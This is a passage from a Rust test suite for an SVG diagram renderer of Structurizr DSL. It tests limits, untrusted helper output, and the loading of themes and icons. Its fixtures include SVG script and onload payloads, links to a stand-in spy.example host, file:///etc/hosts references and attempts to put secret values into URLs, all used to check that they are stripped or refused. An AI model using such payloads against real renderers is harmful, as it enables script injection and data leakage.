            assert_eq!((&*f.code, f.message), ("NoSuchKey", format!("no{NEXT}around, people, inside")));
        }
        other => panic!("{other:?}"),
    }
}

/// Twice the same file, with other values: it is read each time.
#[test]
fn a_file_with_values() {
    let mut tab = Tab::new("dsl-values");
    let d = drawer(Path::new(&*PROGRAM));
    tab.write("one.dsl", "person \"I am ${WHO}\"");
    let svg = tab.draw_model(&d, "!var WHO Ann\n!include one.dsl\n!var WHO Bob\n!include one.dsl").unwrap().svg;
    assert!(svg.contains(">I am Ann<") && svg.contains(">I am Bob<"), "{svg}");
    match tab.draw_model(&d, "!include one.dsl\n!include one.dsl") {
        Err(Trouble::At(spot, trouble)) => {
            assert_eq!((spot.line, spot.file), (4, Some(("one.dsl".into(), 1))));
            assert!(matches!(*trouble, Trouble::Failed(f) if !f.message.contains(NEXT)));
        }
        other => panic!("{other:?}"),
    }
}

/// A click leads to the line where the element or the relationship is declared; an implied one has the line of its own.
#[test]
fn parts_of_a_view_have_lines() {
    let drawer = drawer(Path::new(&*PROGRAM));
    let text = "workspace {\n  model {\n    u = person Ann\n    s = softwareSystem Shop {\n      w = container Web\n    }\n    u -> w \"Buys here\"\n  }\n}";
    let drawing = drawn(&drawer, structurizr(text));
    for (words, line) in [("Ann", 3), ("Shop", 4), ("Buys here", 7)] {
        let [x, y, w, h] = area_of(&drawing, words);
        let spot = diagram_map::spot(&drawing.spots, x + w / 2.0, y + h / 2.0);
        assert_eq!(spot.map(|s| s.line), Some(line), "{words}");
    }
    let container = drawing.views.iter().find(|v| v.kind == ViewKind::Container).unwrap().id;
    let drawing = drawn(&drawer, Source { view: Some(container), ..structurizr(text) });
    let [x, y, w, h] = area_of(&drawing, "Web");
    assert_eq!(diagram_map::spot(&drawing.spots, x + w / 2.0, y + h / 2.0).map(|s| s.line), Some(5));

    // An instance has its own line, and what is between instances that of the relationship it follows from.
    let text = "workspace {\n  model {\n    a = softwareSystem Shop\n    b = softwareSystem Bank\n    a -> b Pays\n    deploymentEnvironment Live {\n\
                      deploymentNode Server {\n        instanceOf a\n        instanceOf b\n      }\n    }\n  }\n  views {\n    deployment * Live {\n      include *\n    }\n  }\n}";
    let drawing = drawn(&drawer, structurizr(text));
    for (words, line) in [("Shop", 8), ("Bank", 9), ("Pays", 5), ("Server", 7)] {
        let [x, y, w, h] = area_of(&drawing, words);
        let spot = diagram_map::spot(&drawing.spots, x + w / 2.0, y + h / 2.0);
        assert_eq!(spot.map(|s| s.line), Some(line), "{words}");
    }
}

/// The user changes to another view of 50 elements and 100 relationships: half a second in the app. A test may run on a
/// busy machine and with a program that is not optimized.
#[test]
fn views_change_quickly() {
    let people: String = (0..50).map(|i| format!("p{i} = softwareSystem \"System {i}\" \"What it does\"\n")).collect();
    let related: String =
        (0..100).map(|i| format!("p{} -> p{} \"Asks {i}\" HTTPS\n", i % 50, (i * 7 + 3) % 50)).collect();
    let view = |key: &str| format!("systemLandscape {key} {{\ninclude *\n}}\n");
    let views: String = ["a", "b", "c", "d", "e", "f"].map(view).concat();
    let text = format!("workspace {{\nmodel {{\n{people}{related}}}\nviews {{\n{views}}}\n}}");
    let drawer = drawer(Path::new(&*PROGRAM));
    let all = drawn(&drawer, structurizr(&text)).views;
    let mut best = LONG;
    for view in &all[1..] {
        let start = Instant::now();
        let drawing = drawn(&drawer, Source { view: Some(view.id), ..structurizr(&text) });
        println!("{}: {:?}, {} KB", view.key, start.elapsed(), drawing.svg.len() >> 10);
        best = best.min(start.elapsed());
    }
    assert!(best < Duration::from_secs(2), "{best:?}");
}

/// None of these takes the program down, or more time than there is.
#[test]
fn texts_that_are_too_much() {
    let drawer = drawer_with(Path::new(&*PROGRAM), LONGEST, NEVER_IDLE);
    let model = |text: &str| format!("workspace {{\nmodel {{\n{text}\n}}\n}}");
    let failure = |text: &str| {
        drawer.0.draw(1, structurizr(text));
        match drawer.1.recv_timeout(LONG).unwrap().1 {
            Err(Trouble::Failed(f)) => (f.fault, f.code),
            other => panic!("{other:?}"),
        }
    };
    let long = "x".repeat(60_000);
    let instances = "instanceOf a\n".repeat(500);
    let environment = |name: &str| format!("deploymentEnvironment {name} {{\ndeploymentNode N {{\n{instances}}}\n}}\n");
    let twice = format!("a = softwareSystem A\na -> a Asks\n{}{}", environment("One"), environment("Two"));
    let steps = "a -> b\n".repeat(2001);
    for (text, code) in [
        ("x {\n".repeat(60_000), "TooDeep"),
        (twice, "TooManyRelations"),
        (format!("a = person A\nb = person B\na -> b\n}}\nviews {{\ndynamic * {{\n{steps}}}"), "TooManySteps"),
        (
            format!("a = person A\nb = person B\n{}", (0..15_000).map(|i| format!("a -> b {i}\n")).collect::<String>()),
            "TooManyRelations",
        ),
        ((0..10_000).map(|i| format!("person {i}\n")).collect(), "TooManyElements"),
        (format!("person {}", "a".repeat(250_000)), "TooLongText"),
        (format!("!var A x\n{}", (0..64).map(|_| "!var A \"${A}${A}\"\n").collect::<String>()), "TooLongValues"),
        (format!("!const A {long}\n{}", "person ${A}\n".repeat(10_000)), "TooLongText"),
        (format!("!const A {long}\n{}", "!var B ${A}\n".repeat(10_000)), "TooLongValues"),
    ] {
        let text =
            if code == "TooDeep" { format!("workspace {{\nmodel {{\nproperties {{\n{text}") } else { model(&text) };
        assert!(text.len() < LARGEST_TEXT, "{code}: {}", text.len());
        assert_eq!(failure(&text), (Fault::Limit, code.to_string()));
    }
    let good = drawn(&drawer, structurizr(&model("person \"${HOME}\"")));
    assert!(good.svg.contains("${HOME}"), "{}", good.svg);
}

/// The list of views comes from a program that nobody trusts.
#[test]
fn wrong_lists_of_views() {
    type One<'a> = (u8, u8, &'a str, &'a str);
    let list = |all: &[One]| {
        let mut out = (all.len() as u32).to_le_bytes().to_vec();
        for (i, (kind, marks, name, key)) in all.iter().enumerate() {
            out.extend((i as u64).to_le_bytes());
            out.extend([*kind, *marks]);
            for text in [name, key] {
                out.extend((text.len() as u32).to_le_bytes());
                out.extend(text.as_bytes());
            }
        }
        out
    };
    let picture = |views: &[u8]| {
        // After the views: how many icons it wants, and the picture.
        let (bytes, svg) = (good().bytes(), good().svg.len() + 8);
        let at = bytes.len() - svg;
        read_drawing(&mut &*[&bytes[..at - 4], views, &bytes[at..]].concat())
    };
    let error = |views: &[u8]| {
        let bytes = Failure::new(Fault::Text, 1, "x").bytes();
        read_drawing(&mut &*[&bytes[..bytes.len() - 4], views].concat())
    };
    let (long, key) = ("Ж".repeat(LARGEST_VIEW_NAME / 2), "k".repeat(LARGEST_VIEW_KEY));
    let mut most: Vec<One> = vec![(0, 0, &long, &key); MOST_VIEWS];
    most[0].1 = 2;
    assert!(list(&most).len() <= LARGEST_VIEWS);
    assert_eq!(picture(&list(&most)).unwrap().unwrap().views.len(), MOST_VIEWS);
    assert_eq!(error(&list(&most)).unwrap().unwrap_err().views.len(), MOST_VIEWS);
    // What the program writes is always within the limits.
    let names = "Ж".repeat(1000);
    let view = |i: u64| View {
        id: i,
        kind: ViewKind::Image,
        name: names.clone(),
        key: names.clone(),
        made: true,
        first: i == 0,
    };
    let views: Views = (0..MOST_VIEWS as u64).map(view).collect();
    let read = read_drawing(&mut &*Drawing { views: views.clone(), ..good() }.bytes()).unwrap().unwrap();
    assert_eq!((read.views.len(), &*read.views[499].name), (MOST_VIEWS, &*long));
    let failure = Failure { views, ..Failure::new(Fault::Text, 1, "x") };
    assert_eq!(read_drawing(&mut &*failure.bytes()).unwrap().unwrap_err().views, read.views);

    let longer = "x".repeat(LARGEST_VIEW_NAME + 1);
    let large = "x".repeat(300);
    let mut too_large: Vec<One> = vec![(0, 0, &large, ""); MOST_VIEWS];
    too_large[0].1 = 2;
    assert!(list(&too_large).len() > LARGEST_VIEWS);
    let mut one_more = most.clone();
    one_more.push(one_more[1]);
    for (name, views) in [
        ("501", list(&one_more)),
        ("a count without views", u32::MAX.to_le_bytes().to_vec()),
        ("128 KB", list(&too_large)),
        ("a long name", list(&[(0, 2, &longer, "")])),
        ("a long key", list(&[(0, 2, "", &longer[..LARGEST_VIEW_KEY + 1])])),
        ("a kind", list(&[(9, 2, "a", "")])),
        ("marks", list(&[(0, 6, "a", "")])),
        ("no first", list(&[(0, 0, "a", "")])),
        ("two first", list(&[(0, 2, "a", ""), (0, 2, "b", "")])),
    ] {
        assert!(picture(&views).is_err() && error(&views).is_err(), "{name}");
    }
    // And the plugin takes such an answer for none.
    let fake = Fake::answering("views", &[&good().bytes()[..], b"x"].concat());
    let (d, rx) = drawer(&fake.path);
    d.draw(1, structurizr("x"));
    assert_eq!(rx.recv_timeout(LONG).unwrap().1, Err(Trouble::NoAnswer));
}

/// The list is there before the picture: a view that is not drawn does not take away the others.
#[test]
fn a_view_that_is_not_drawn_leaves_the_list() {
    let views: Views = (0..2u64)
        .map(|i| View {
            id: i + 1,
            kind: ViewKind::Container,
            name: "a".into(),
            key: "k".into(),
            made: false,
            first: i == 0,
        })
        .collect();
    let of_view = |trouble| Err(Trouble::OfView(views.clone(), Box::new(trouble)));
    // It ends, crashes twice, or says something wrong.
    for (name, end) in [("ends", "exit 0"), ("crashes", "kill -TRAP $$"), ("lies", "echo wrong; cat")] {
        let fake = Fake::new(&format!("view-{name}"), &format!("head -c 1 >/dev/null; cat answer; {end}"));
        std::fs::write(fake.folder.join("answer"), views_bytes(&views)).unwrap();
        let (d, rx) = drawer(&fake.path);
        d.draw(1, structurizr("x"));
        assert_eq!(rx.recv_timeout(LONG).unwrap().1, of_view(Trouble::NoAnswer), "{name}");
        // In the other languages there is no list.
        d.draw(2, source("x"));
        assert_eq!(rx.recv_timeout(LONG).unwrap().1, Err(Trouble::NoAnswer), "{name}");
    }
    let fake = Fake::answering("view-hangs", &views_bytes(&views));
    let (d, rx) = drawer_with(&fake.path, Duration::from_secs(2), NEVER_IDLE);
    d.draw(1, structurizr("x"));
    assert_eq!(rx.recv_timeout(LONG).unwrap().1, of_view(Trouble::TooLong));
    // Two lists, or a wrong one.
    let twice = [views_bytes(&views), views_bytes(&views), good().bytes()].concat();
    let fake = Fake::answering("view-twice", &twice);
    let (d, rx) = drawer(&fake.path);
    d.draw(1, structurizr("x"));
    assert_eq!(rx.recv_timeout(LONG).unwrap().1, of_view(Trouble::NoAnswer));
    let fake = Fake::answering("view-wrong", b"ZNV1\xff\xff\xff\xff");
    let (d, rx) = drawer(&fake.path);
    d.draw(1, structurizr("x"));
    assert_eq!(rx.recv_timeout(LONG).unwrap().1, Err(Trouble::NoAnswer));
}

/// The same with the real program: its first view is too much, and the second one is drawn all the same.
#[test]
fn a_slow_first_view_does_not_hide_the_others() {
    let drawer = drawer_with(Path::new(&*PROGRAM), Duration::from_secs(3), NEVER_IDLE);
    let text = include_str!("structurizr/slow-first-view.dsl");
    // The first process also loads the engine.
    drawn(&drawer, structurizr("workspace {\nmodel {\nperson A\n}\n}"));
    drawer.0.draw(1, structurizr(text));
    let views = match drawer.1.recv_timeout(LONG).unwrap().1 {
        Err(Trouble::OfView(views, trouble)) if *trouble == Trouble::TooLong => views,
        other => panic!("{:?}", other.map(|d| d.size)),
    };
    assert_eq!(views.iter().map(|v| &*v.key).collect::<Vec<_>>(), ["all", "small"]);
    assert!(views[0].first);
    let small = drawn(&drawer, Source { view: Some(views[1].id), ..structurizr(text) });
    assert_eq!((&*small.kind, small.views), ("systemContext", views));
}

/// Pictures of Structurizr are cleaned as all the others.
#[test]
fn a_view_of_a_bad_program_is_cleaned() {
    let svg = "<svg xmlns=\"http://www.w3.org/2000/svg\" xmlns:xlink=\"http://www.w3.org/1999/xlink\" viewBox=\"0 0 4 2\">\
               <script>alert(1)</script><foreignObject><b>x</b></foreignObject><image href=\"https://a.b/x.png\"/>\
               <a xlink:href=\"https://a.b\"><rect width=\"4\" height=\"2\" fill=\"url(https://a.b/x)\" data-line=\"9\"/></a></svg>";
    let fake = Fake::answering("evil-view", &Drawing { svg: svg.into(), ..good() }.bytes());
    let d = drawer(&fake.path);
    let drawing = drawn(&d, Source { view: Some(7), ..structurizr("workspace") });
    for bad in ["script", "alert", "foreignObject", "a.b", "href", "data-line"] {
        assert!(!drawing.svg.contains(bad), "{bad}: {}", drawing.svg);
    }
    assert!(drawing.svg.contains("<rect"));
    assert!(drawing.spots.iter().all(|s| s.link.is_none() && s.line == 0), "{:?}", drawing.spots);
}

// ---- Themes and icons ------------------------------------------------------------------------------------------

/// A PNG of one red pixel.
const RED: &str = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFBQIAX8jx0gAAAABJRU5ErkJggg==";
/// With a script, a picture from the web and one of the disk.
const SVG: &str = r##"<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="20" height="10"
    onload="alert(1)"><script>alert(2)</script><image xlink:href="https://spy.example/x.png" width="9" height="9"/>
    <image href="file:///etc/hosts" width="9" height="9"/><rect width="20" height="10" fill="#00ff00"/></svg>"##;

fn unpack(base64: &str) -> Vec<u8> {
    const DIGITS: &str = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let digits = base64.trim_end_matches('=').chars().map(|c| DIGITS.find(c).unwrap() as u32);
    let bits: String = digits.map(|d| format!("{d:06b}")).collect();
    (0..bits.len() / 8).map(|i| u8::from_str_radix(&bits[i * 8..i * 8 + 8], 2).unwrap()).collect()
}

impl Tab {
    fn icon(&mut self, address: &str, data: &[u8]) {
        self.access.icons.insert(Address::written(address).unwrap(), Page::Icon(data.into()));
    }

    /// Two systems, with this in `views`.
    fn styled(&mut self, drawer: &(Drawer, Answers), views: &str) -> Result<Drawing, Trouble> {
        self.styled_model(drawer, "a = softwareSystem A \"\" Own\nb = softwareSystem B", views)
    }

    fn styled_model(&mut self, drawer: &(Drawer, Answers), model: &str, views: &str) -> Result<Drawing, Trouble> {
        let text = format!(
            "workspace {{\nmodel {{\n{model}\n}}\nviews {{\nsystemLandscape {{\ninclude *\n}}\n{views}\n}}\n}}"
        );
        self.access.epoch += 1;
        drawer.0.draw(1, Source { includes: Some(Arc::new(self.access.clone())), ..structurizr(&text) });
        drawer.1.recv_timeout(LONG).unwrap().1
    }
}

fn web(addresses: &[&str]) -> std::collections::BTreeSet<Address> {
    addresses.iter().map(|a| Address::written(a).unwrap()).collect()
}

/// AC-10: the picture is there before anything is asked for, and each step names all that it will ask for.
#[test]
fn a_theme_comes_in_steps() {
    let d = drawer(&WITH_ICONS);
    let mut tab = Tab::new("theme");
    let views = "theme https://a.b/t/theme.json\nstyles {\nelement Own {\nicon https://a.b/own.png?raw=true\n}\n}";
    let plain = tab.styled(&d, "").unwrap();
    let drawn = tab.styled(&d, views).unwrap();
    assert_eq!(drawn.svg, plain.svg);
    assert!(plain.lacks == Lacks::default() && drawn.warnings.is_empty());
    let first = Needs {
        addresses: web(&["https://a.b/t/theme.json"]),
        icons: web(&["https://a.b/own.png?raw=true"]),
        ..Needs::default()
    };
    assert_eq!(drawn.lacks, Lacks { needs: first, problems: vec![] });

    // The theme names icons: a new question. An icon that no element has is not asked about.
    let theme = r##"{"elements": [{"tag": "Element", "background": "#123456", "icon": "i/dot.svg"},
        {"tag": "Own", "icon": "own.png"}, {"tag": "Nobody", "icon": "https://a.b/nobody.png"}]}"##;
    tab.page("https://a.b/t/theme.json", theme);
    tab.icon("https://a.b/own.png?raw=true", &unpack(RED));
    let drawn = tab.styled(&d, views).unwrap();
    assert!(drawn.svg.contains("#123456") && drawn.svg.matches("<image ").count() == 1, "{}", drawn.svg);
    let second = Needs { of_themes: web(&["https://a.b/t/i/dot.svg"]), ..Needs::default() };
    assert_eq!(drawn.lacks, Lacks { needs: second, problems: vec![] });

    // AC-13: what does not come takes nothing away.
    let dot = Address::written("https://a.b/t/i/dot.svg").unwrap();
    tab.access.icons.insert(dot.clone(), Page::Failed);
    let failed = tab.styled(&d, views).unwrap();
    assert_eq!(failed.svg, drawn.svg);
    assert_eq!(failed.lacks, Lacks { needs: Needs::default(), problems: vec![Problem::NotLoaded(dot.to_string())] });
    // A server sends to another address: that one is asked about too.
    let moved = "https://c.d/dot.svg";
    tab.access.icons.insert(dot.clone(), Page::Moved(Address::built(moved).unwrap()));
    assert_eq!(tab.styled(&d, views).unwrap().lacks.needs.of_themes, web(&[moved]));

    // The bytes of the server are nowhere in the picture.
    tab.icon(moved, SVG.as_bytes());
    let whole = tab.styled(&d, views).unwrap();
    assert_eq!((whole.svg.matches("<image ").count(), &whole.lacks), (2, &Lacks::default()));
    assert_eq!(whole.svg.matches("href=\"").count(), whole.svg.matches("href=\"data:image/png;base64,").count());
    for bad in ["script", "alert", "onload", "spy", "file:", "svg+xml", RED] {
        assert!(!whole.svg.contains(bad), "{bad}: {}", whole.svg);
    }
    assert!(whole.svg.contains(">A<") && whole.svg.contains(">B<"));
}

/// Themes and icons of the disk, and of the text itself.
#[test]
fn styling_from_the_disk() {
    let d = drawer(&WITH_ICONS);
    let mut tab = Tab::new("styling");
    tab.write("t.json", r##"{"elements": [{"tag": "Element", "background": "#123456", "icon": "a.svg"}]}"##);
    tab.write("a.svg", SVG);
    let drawn = tab.styled(&d, "theme t.json").unwrap();
    assert!(drawn.svg.contains("#123456") && drawn.svg.matches("<image ").count() == 2, "{:?}", drawn.lacks);
    assert_eq!(drawn.lacks, Lacks::default());
    let own = format!("styles {{\nelement Own {{\nicon data:image/png;base64,{RED}\n}}\n}}");
    let drawn = tab.styled(&d, &own).unwrap();
    assert_eq!((drawn.svg.matches("<image ").count(), drawn.lacks), (1, Lacks::default()));

    // Another folder: the user is asked.
    let (outer, icon) = (tab.root.join("o.json"), tab.root.join("o.png"));
    std::fs::write(&outer, r#"{"elements": [{"tag": "Element", "icon": "o.png"}]}"#).unwrap();
    std::fs::write(&icon, unpack(RED)).unwrap();
    let files = |f: &Path| Lacks { needs: Needs { files: [f.into()].into(), ..Needs::default() }, problems: vec![] };
    assert_eq!(tab.styled(&d, "theme ../o.json").unwrap().lacks, files(&outer));
    tab.access.files.insert(outer);
    assert_eq!(tab.styled(&d, "theme ../o.json").unwrap().lacks, files(&icon));
    tab.access.files.insert(icon);
    assert_eq!(tab.styled(&d, "theme ../o.json").unwrap().svg.matches("<image ").count(), 2);
}

/// Whatever is wrong with a theme or an icon, the picture stays, and what is not asked about is not in the needs.
#[test]
fn bad_styling_leaves_the_picture() {
    let d = drawer(&WITH_ICONS);
    let mut tab = Tab::new("bad-styling");
    tab.write("large.json", &" ".repeat(LARGEST_FILE + 1));
    tab.write("page.json", "<html>");
    tab.write("bad.png", "not a picture");
    tab.write("const.dsl", "!const KEY secret");
    let lack = |problem: Problem| Lacks { problems: vec![problem], ..Lacks::default() };
    let plain = tab.styled(&d, "").unwrap().svg;
    let icon = |name: &str| format!("styles {{\nelement Own {{\nicon {name}\n}}\n}}");
    for (views, problem) in [
        ("theme large.json".into(), Problem::TooLarge("large.json".into())),
        ("theme none.json".into(), Problem::NoFile("none.json".into())),
        ("theme http://a.b/t.json".into(), Problem::BadAddress("http://a.b/t.json".into())),
        ("theme file:///etc/hosts".into(), Problem::BadAddress("file:///etc/hosts".into())),
        (icon("bad.png"), Problem::BadIcon("bad.png".into())),
        (icon("data:image/png;base64,!"), Problem::BadIcon("data:image/png;base64,!".into())),
        (icon("data:image/png;base64,AAAA"), Problem::BadIcon("data:image/png;base64,AAAA".into())),
    ] {
        let drawn = tab.styled(&d, &views).unwrap();
        assert_eq!((drawn.lacks, drawn.svg == plain), (lack(problem), true), "{views}");
    }
    let drawn = tab.styled(&d, "theme page.json").unwrap();
    assert_eq!((&*drawn.warnings[0].code, &*drawn.warnings[0].text), ("BadTheme", "page.json"));
    assert_eq!((drawn.svg, drawn.lacks), (plain.clone(), Lacks::default()));

    // A value of another file is not put into an address: it is only said that nothing is loaded.
    let model = "a = softwareSystem A \"\" Own\nb = softwareSystem B\n!include const.dsl";
    let views = "theme https://a.b/${KEY}.json\nstyles {\nelement Own {\nicon https://a.b/${KEY}.png\n}\n}";
    let drawn = tab.styled_model(&d, model, views).unwrap();
    assert_eq!((drawn.svg, drawn.lacks), (plain.clone(), Lacks::default()));
    assert_eq!((&*drawn.warnings[0].code, &*drawn.warnings[0].text), ("Foreign", "11, 14"));

    // Of a theme from the web nothing is read on the disk, and nothing can be put into an address.
    let names = [
        "/etc/hosts",
        "~/a.png",
        "file:///etc/hosts",
        "file:a.png",
        "https://a.b/x.png?key=1",
        "https://a.b:81/x.png",
        "x.png?key=1",
    ];
    for name in names {
        tab.page("https://a.b/t/theme.json", &format!(r#"{{"elements": [{{"tag": "Element", "icon": "{name}"}}]}}"#));
        let drawn = tab.styled(&d, "theme https://a.b/t/theme.json").unwrap();
        assert_eq!((drawn.lacks.needs, drawn.svg == plain), (Needs::default(), true), "{name}");
        let problem = match name {
            "/etc/hosts" | "~/a.png" => Problem::DiskFromWeb(name.into()),
            _ => Problem::BadAddress(name.into()),
        };
        assert_eq!(drawn.lacks.problems, [problem], "{name}");
    }
}

/// The process that draws has seen the text and all its files. An icon that it makes up is a mistake, not a question,
/// and the names of a theme are asked of a process that has seen nothing.
#[test]
fn a_program_that_makes_up_icons() {
    let script =
        "while :; do sign=$(head -c 4); echo $$ $sign >>signs; case $sign in ZNT1) cat names;; *) cat answer;; esac; \
                  while [ ! -e next ]; do sleep 0.05; done; done";
    for (name, wanted, is_right) in [
        ("listed", (1, "a.png"), true),
        ("made-up", (1, "secret.png"), false),
        ("address", (1, "https://spy.example/secret"), false),
        ("of-nobody", (2, "a.png"), false),
        ("of-none", (0, "a.png"), false),
    ] {
        let fake = Fake::new(&format!("icons-{name}"), script);
        let answer = Drawing { wanted: vec![(wanted.0, wanted.1.into())], ..good() };
        std::fs::write(fake.folder.join("answer"), answer.bytes()).unwrap();
        std::fs::write(fake.folder.join("names"), names_bytes(&["a.png".into(), "b.png".into()])).unwrap();
        let d = drawer(&fake.path);
        let mut tab = Tab::new(name);
        tab.page("https://a.b/t/theme.json", "{}");
        let drawn = tab.styled(&d, "theme https://a.b/t/theme.json");
        if is_right {
            assert_eq!(drawn.unwrap().lacks.needs.of_themes, web(&["https://a.b/t/a.png"]));
        } else {
            assert_eq!(drawn.unwrap_err(), Trouble::NoAnswer, "{name}");
        }
        let signs = std::fs::read_to_string(fake.folder.join("signs")).unwrap();
        let signs: Vec<_> = signs.lines().map(|l| l.split_once(' ').unwrap()).collect();
        assert_eq!(signs[0].1, "ZND7");
        // Another process, and that is its first request.
        if wanted.0 == 1 {
            assert_eq!(signs[1].1, "ZNT1", "{name}");
            assert_ne!(signs[0].0, signs[1].0, "{name}");
        } else {
            assert_eq!(signs.len(), 1, "{name}");
        }
    }
}

/// A workspace with one system. Another one goes on with it and has one more.
const BASE: &str = "workspace {\nmodel {\na = softwareSystem A \"\" Own\n}\nviews {\nsystemLandscape base {\ninclude *\n}\nLOOKS\n}\n}";
const LOOKS: &str = "theme t.json\nstyles {\nelement Own {\nicon i.svg\n}\n}";
const BLUE: &str = r##"{"elements": [{"tag": "Element", "background": "#123456"}]}"##;

fn base(looks: &str) -> String {
    BASE.replace("LOOKS", looks)
}

/// It goes on with a base. `above` stands before it.
fn goes_on(above: &str, path: &str, looks: &str) -> String {
    let model = "model {\nb = softwareSystem B \"\" Own\n}";
    format!("{above}\nworkspace extends {path} {{\n{model}\nviews {{\nsystemLandscape next {{\ninclude *\n}}\n{looks}\n}}\n}}")
}

impl Tab {
    fn view(&mut self, drawer: &(Drawer, Answers), text: &str, key: &str) -> Drawing {
        self.access.epoch += 1;
        let includes = Some(Arc::new(self.access.clone()));
        drawer.0.draw(1, Source { includes, key: Some(key.into()), ..structurizr(text) });
        drawer.1.recv_timeout(LONG).unwrap().1.unwrap_or_else(|e| panic!("{key}: {e:?}\n{text}"))
    }
}

/// How many elements have the color of the theme and an icon.
fn dressed(drawing: &Drawing) -> (usize, usize) {
    (drawing.svg.matches("fill=\"#123456\"").count(), drawing.svg.matches("<image ").count())
}

/// They are for the views of both, and their paths start at the file of the base.
#[test]
fn looks_of_a_workspace_that_is_extended() {
    let d = drawer(&WITH_ICONS);
    let mut tab = Tab::new("extended-looks");
    std::fs::create_dir_all(tab.root.join("doc/sub")).unwrap();
    tab.write("sub/base.dsl", &base(LOOKS));
    tab.write("sub/t.json", BLUE);
    tab.write("sub/i.svg", SVG);
    // These would be taken if a path started at the document.
    tab.write("t.json", r##"{"elements": [{"tag": "Element", "background": "#ff0000"}]}"##);
    tab.write("i.svg", "not a picture");
    let text = goes_on("", "sub/base.dsl", "");
    for (key, elements) in [("base", 1), ("next", 2)] {
        let drawn = tab.view(&d, &text, key);
        assert_eq!((dressed(&drawn), drawn.lacks), ((elements, elements), Lacks::default()), "{key}");
        assert!(drawn.warnings.is_empty(), "{key}: {:?}", drawn.warnings);
    }

    // Another folder: each file is asked about, by its own place.
    let far = tab.root.join("far");
    std::fs::create_dir_all(&far).unwrap();
    let files = ["base.dsl", "t.json", "i.svg"].map(|name| far.join(name));
    for (file, text) in files.iter().zip([&base(LOOKS), BLUE, SVG]) {
        std::fs::write(file, text).unwrap();
    }
    tab.access.files.insert(files[0].clone());
    let text = goes_on("", "../far/base.dsl", "");
    let asked = Needs { files: files[1..].iter().cloned().collect(), ..Needs::default() };
    let drawn = tab.view(&d, &text, "next");
    assert_eq!((dressed(&drawn), drawn.lacks), ((0, 0), Lacks { needs: asked, problems: vec![] }));
    tab.access.files.extend(files);
    assert_eq!(dressed(&tab.view(&d, &text, "next")), (2, 2));
}

/// A theme that both name is one, and its icons are asked for once. The text is stronger than its base.
#[test]
fn a_theme_of_both_workspaces() {
    let d = drawer(&WITH_ICONS);
    let mut tab = Tab::new("both-looks");
    let theme = "https://a.b/t.json";
    let own = |color: &str| format!("theme {theme}\nstyles {{\nelement Own {{\ncolor {color}\n}}\n}}");
    tab.write("base.dsl", &base(&own("#aa0000")));
    let text = goes_on("", "base.dsl", &own("#00aa00"));
    let lacks = |addresses: &[&str], of_themes: &[&str]| {
        let needs = Needs { addresses: web(addresses), of_themes: web(of_themes), ..Needs::default() };
        Lacks { needs, problems: vec![] }
    };
    assert_eq!(tab.view(&d, &text, "next").lacks, lacks(&[theme], &[]));
    tab.page(theme, r##"{"elements": [{"tag": "Element", "background": "#123456", "icon": "i.svg"}]}"##);
    assert_eq!(tab.view(&d, &text, "next").lacks, lacks(&[], &["https://a.b/i.svg"]));
    tab.icon("https://a.b/i.svg", SVG.as_bytes());
    for (key, elements) in [("base", 1), ("next", 2)] {
        let drawn = tab.view(&d, &text, key);
        assert_eq!((dressed(&drawn), &drawn.lacks), ((elements, elements), &Lacks::default()), "{key}");
        assert!(drawn.svg.contains("#00aa00") && !drawn.svg.contains("#aa0000"), "{key}");
    }
}

/// What it names waits for the user, and nothing of the disk is there for it.
#[test]
fn looks_of_a_base_from_the_web() {
    let d = drawer(&WITH_ICONS);
    let mut tab = Tab::new("web-looks");
    tab.write("t.json", BLUE);
    tab.write("i.svg", SVG);
    let (path, theme, icon) = ("https://a.b/x/base.dsl", "https://a.b/x/t.json", "https://a.b/x/i.svg");
    tab.page(path, &base(LOOKS));
    let text = goes_on("", path, "");
    let drawn = tab.view(&d, &text, "next");
    let needs = Needs { addresses: web(&[theme]), icons: web(&[icon]), ..Needs::default() };
    assert_eq!((dressed(&drawn), drawn.lacks), ((0, 0), Lacks { needs, problems: vec![] }));
    tab.page(theme, BLUE);
    tab.icon(icon, SVG.as_bytes());
    assert_eq!(dressed(&tab.view(&d, &text, "next")), (2, 2));

    for far in [tab.access.folder.clone().unwrap().to_string_lossy().into_owned(), "~".into()] {
        let (theme, icon) = (format!("{far}/t.json"), format!("{far}/i.svg"));
        tab.page(path, &base(&LOOKS.replace("t.json", &theme).replace("i.svg", &icon)));
        let drawn = tab.view(&d, &text, "next");
        let problems = vec![Problem::DiskFromWeb(theme), Problem::DiskFromWeb(icon)];
        assert_eq!((dressed(&drawn), drawn.lacks), ((0, 0), Lacks { problems, ..Lacks::default() }));
    }
}

/// The program knows the values of both, but an address has only those of its own text, and only while they count.
#[test]
fn values_in_looks_of_an_extended_workspace() {
    let d = drawer(&WITH_ICONS);
    let mut tab = Tab::new("extended-values");
    let looks = |key: &str| {
        format!("theme https://a.b/${{{key}}}.json\nstyles {{\nelement Own {{\nicon https://a.b/${{{key}}}.svg\n}}\n}}")
    };
    tab.write("base.dsl", &format!("!const KEY secret\n{}", base("")));
    tab.write("uses.dsl", &base(&looks("KEY")));
    // A value of the base, also if the text has given it another one above; one of the text in the base.
    for (above, path, own) in [
        ("", "base.dsl", looks("KEY")),
        ("!const KEY mine", "base.dsl", looks("KEY")),
        ("!var KEY mine", "base.dsl", looks("KEY")),
        ("!const KEY mine", "uses.dsl", String::new()),
        ("!const MINE mine", "base.dsl", looks("MINE")),
    ] {
        let drawn = tab.view(&d, &goes_on(above, path, &own), "next");
        assert_eq!((dressed(&drawn), drawn.lacks), ((0, 0), Lacks::default()), "{above} {path}");
        assert_eq!(drawn.warnings.iter().map(|w| &*w.code).collect::<Vec<_>>(), ["Foreign"], "{above} {path}");
    }
    // Below that line its own value is its own.
    let text = goes_on("", "base.dsl", &looks("MINE")).replacen("model {", "!const MINE mine\nmodel {", 1);
    let needs =
        Needs { addresses: web(&["https://a.b/mine.json"]), icons: web(&["https://a.b/mine.svg"]), ..Needs::default() };
    assert_eq!(tab.view(&d, &text, "next").lacks, Lacks { needs, problems: vec![] });
}

/// Whatever happens after the first picture, it stays, and it is said that icons are missing.
#[test]
fn icons_never_take_the_picture_away() {
    // The process that has read the theme `{}` to its end draws the second picture.
    let script = "while :; do sign=$(dd bs=1 count=4 2>/dev/null); \
